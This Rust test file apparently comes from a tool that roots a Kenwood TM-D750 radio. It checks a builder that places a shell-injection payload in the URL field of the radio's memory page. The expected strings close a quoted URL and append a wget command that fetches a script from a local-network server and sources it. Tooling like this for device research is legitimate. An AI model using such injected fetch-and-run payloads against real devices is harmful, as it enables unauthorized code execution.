//! Tests for the URL payload and the MCP URL page bytes.

use clap as _;
use cli_console as _;
use kenwood_tmd750 as _;
use kenwood_transport as _;
use rand_core as _;
use serde as _;
use serde_json as _;
use sha2 as _;
use ssh_key as _;
use tempfile as _;
use thiserror as _;
use time as _;
use tiny_http as _;
use tmd750_emu as _;
use tmd750_fw as _;
use tmd750_panel as _;
use tokio as _;
use toml as _;

use std::net::Ipv4Addr;

use tmd750_linux::url::{
    COPY_PAGE_ADDRESSES, PRIMARY_PAGE_ADDRESS, PRIMARY_PAGE_LEN, URL_FIELD_LEN, URL_FIELD_OFFSET,
    apply_payload_to_page, build_payload, copy_field, primary_field,
};

const IP: Ipv4Addr = Ipv4Addr::new(192, 168, 88, 15);
const PORT: u16 = 8000;

fn page(fill: u8) -> Vec<u8> {
    vec![fill; PRIMARY_PAGE_LEN]
}

#[test]
fn default_payload_uses_the_local_probe_and_command_loop() {
    let payload = build_payload(None, IP, PORT).unwrap();
    assert_eq!(
        payload,
        "'http://192.168.88.15:8000/x';wget -qO /tmp/p http://192.168.88.15:8000/p;. /tmp/p"
    );
    assert_eq!(payload.len(), 82, "the default payload is 82 bytes");
    assert!(payload.len() <= URL_FIELD_LEN, "it fits the 96-byte field");
}

#[test]
fn custom_probe_replaces_only_the_first_url() {
    let probe = "https://example.test/xlx_hostfile.txt";
    let payload = build_payload(Some(probe), IP, PORT).unwrap();
    assert_eq!(
        payload,
        "'https://example.test/xlx_hostfile.txt';wget -qO /tmp/p http://192.168.88.15:8000/p;. /tmp/p"
    );
    assert!(
        payload.starts_with(&format!("'{probe}'")),
        "the quoted probe comes first"
    );
    assert!(
        payload.contains("http://192.168.88.15:8000/p"),
        "the command loop is still the local server"
    );
}

#[test]
fn custom_probe_shell_metacharacters_are_quoted() {
    let payload = build_payload(Some("https://example.test/a b&c"), IP, PORT).unwrap();
    assert_eq!(
        payload,
        "'https://example.test/a b&c';wget -qO /tmp/p http://192.168.88.15:8000/p;. /tmp/p"
    );
    let payload = build_payload(Some("https://example.test/it's"), IP, PORT).unwrap();
    assert_eq!(
        payload,
        "'https://example.test/it'\\''s';wget -qO /tmp/p http://192.168.88.15:8000/p;. /tmp/p"
    );
}

#[test]
fn empty_probe_is_the_default() {
    let default = build_payload(None, IP, PORT).unwrap();
    let empty = build_payload(Some(""), IP, PORT).unwrap();
    assert_eq!(empty, default, "an empty probe means the default");
}

#[test]
fn payload_length_limit_is_96_bytes() {
    let suffix = format!(";wget -qO /tmp/p http://{IP}:{PORT}/p;. /tmp/p");
    let room = URL_FIELD_LEN - suffix.len() - 2;
    let prefix = "http://";
    let probe = format!("{prefix}{}", "a".repeat(room - prefix.len()));
    let exact = format!("'{probe}'{suffix}");
    assert_eq!(exact.len(), URL_FIELD_LEN, "exactly 96 bytes");
    let payload = build_payload(Some(&probe), IP, PORT).unwrap();
    assert_eq!(payload, exact, "96 bytes are accepted");

    let too_long = format!("{prefix}{}", "a".repeat(room - prefix.len() + 1));
    let exact_too_long = format!("'{too_long}'{suffix}");
    assert_eq!(exact_too_long.len(), URL_FIELD_LEN + 1, "97 bytes");
    assert!(
        build_payload(Some(&too_long), IP, PORT).is_err(),
        "97 bytes are refused"
    );
}

#[test]
fn payload_is_printable_ascii() {
    let payload = build_payload(None, IP, PORT).unwrap();
    assert!(
        payload.bytes().all(|byte| (0x20..=0x7e).contains(&byte)),
        "the default payload is printable ASCII"
    );
    for bad in ["http://x/\n", "http://x/\t", "http://x/é", "http://x/\x7f"] {
        assert!(
            build_payload(Some(bad), IP, PORT).is_err(),
            "{bad:?} is not printable ASCII"
        );
    }
}

#[test]
fn apply_payload_writes_the_field_and_pads_with_nul() {
    let payload = build_payload(None, IP, PORT).unwrap();
    let mut bytes = page(0xAA);
    apply_payload_to_page(&mut bytes, &payload).unwrap();

    assert_eq!(bytes[0], 0xAA, "byte 0 is preserved");
    assert_eq!(
        &bytes[URL_FIELD_OFFSET..URL_FIELD_OFFSET + payload.len()],
        payload.as_bytes(),
        "the payload starts at byte 1"
    );
    let end = URL_FIELD_OFFSET + payload.len();
    assert!(
        bytes[end..URL_FIELD_OFFSET + URL_FIELD_LEN]
            .iter()
            .all(|byte| *byte == 0),
        "the rest of the field is NUL padded"
    );
    assert!(
        bytes[URL_FIELD_OFFSET + URL_FIELD_LEN..]
            .iter()
            .all(|byte| *byte == 0xAA),
        "the bytes after the field are preserved"
    );
    assert_eq!(primary_field(&bytes).unwrap(), payload, "round trip");
}

#[test]
fn a_full_field_needs_no_nul_terminator() {
    let suffix = format!(";wget -qO /tmp/p http://{IP}:{PORT}/p;. /tmp/p");
    let room = URL_FIELD_LEN - suffix.len() - 2;
    let probe = format!("http://{}", "a".repeat(room - "http://".len()));
    let payload = build_payload(Some(&probe), IP, PORT).unwrap();
    assert_eq!(payload.len(), URL_FIELD_LEN, "the field is full");

    let mut bytes = page(0x11);
    apply_payload_to_page(&mut bytes, &payload).unwrap();
    assert_eq!(
        &bytes[URL_FIELD_OFFSET..URL_FIELD_OFFSET + URL_FIELD_LEN],
        payload.as_bytes(),
        "all 96 bytes are the payload"
    );
    assert_eq!(primary_field(&bytes).unwrap(), payload, "round trip");
}

#[test]
fn apply_payload_preserves_other_page_bytes() {
    let payload = build_payload(None, IP, PORT).unwrap();
    let mut bytes: Vec<u8> = (0..PRIMARY_PAGE_LEN)
        .map(|index| u8::try_from(index).unwrap())
        .collect();
    let before = bytes.clone();
    apply_payload_to_page(&mut bytes, &payload).unwrap();

    assert_eq!(bytes[0], before[0], "byte 0 is untouched");
    assert_eq!(
        &bytes[URL_FIELD_OFFSET + URL_FIELD_LEN..],
        &before[URL_FIELD_OFFSET + URL_FIELD_LEN..],
        "bytes after the field are untouched"
    );
    assert_eq!(primary_field(&bytes).unwrap(), payload, "round trip");
}

#[test]
fn apply_payload_rejects_bad_payloads_and_pages() {
    let mut bytes = page(0);
    assert!(
        apply_payload_to_page(&mut bytes, &"a".repeat(URL_FIELD_LEN + 1)).is_err(),
        "a payload longer than the field is refused"
    );
    assert!(
        apply_payload_to_page(&mut bytes, "bad\npayload").is_err(),
        "a non-printable payload is refused"
    );
    let mut short = vec![0; PRIMARY_PAGE_LEN - 1];
    assert!(
        apply_payload_to_page(&mut short, "http://x/x").is_err(),
        "a page that is not 256 bytes is refused"
    );
}

#[test]
fn copy_field_round_trips() {
    let payload = build_payload(None, IP, PORT).unwrap();
    for address in COPY_PAGE_ADDRESSES {
        assert_eq!(address & 0xFF, 0, "a copy page starts at a page boundary");
        let mut bytes = page(0x55);
        apply_payload_to_page(&mut bytes, &payload).unwrap();
        assert_eq!(copy_field(&bytes).unwrap(), payload, "copy at {address:#x}");
        assert_eq!(bytes[0], 0x55, "byte 0 is preserved");
        assert!(
            bytes[URL_FIELD_OFFSET + URL_FIELD_LEN..]
                .iter()
                .all(|byte| *byte == 0x55),
            "the rest of the copy page is preserved"
        );
    }
}

#[test]
fn field_readers_reject_non_nul_trailing_bytes_and_bad_text() {
    let payload = "http://x/x";
    let mut bytes = page(0);
    apply_payload_to_page(&mut bytes, payload).unwrap();
    bytes[URL_FIELD_OFFSET + payload.len() + 1] = b'x';
    assert!(
        primary_field(&bytes).is_err(),
        "a non-NUL byte after the terminator is refused"
    );
    assert!(
        copy_field(&bytes).is_err(),
        "the copy reader has the same rule"
    );

    let mut bad = page(0);
    bad[URL_FIELD_OFFSET] = 0x01;
    assert!(
        primary_field(&bad).is_err(),
        "a non-printable byte in the field is refused"
    );
    assert!(
        primary_field(&vec![0; PRIMARY_PAGE_LEN - 1]).is_err(),
        "a page that is not 256 bytes is refused"
    );
}

#[test]
fn page_constants_match_the_mcp_layout() {
    assert_eq!(PRIMARY_PAGE_ADDRESS, 0x05_19_00, "primary page address");
    assert_eq!(PRIMARY_PAGE_LEN, 256, "page length");
    assert_eq!(URL_FIELD_OFFSET, 1, "field offset in the page");
    assert_eq!(URL_FIELD_LEN, 96, "field length");
    assert_eq!(
        COPY_PAGE_ADDRESSES,
        [0x05_1a_00, 0x05_1b_00, 0x05_1c_00],
        "copy page addresses"
    );
}
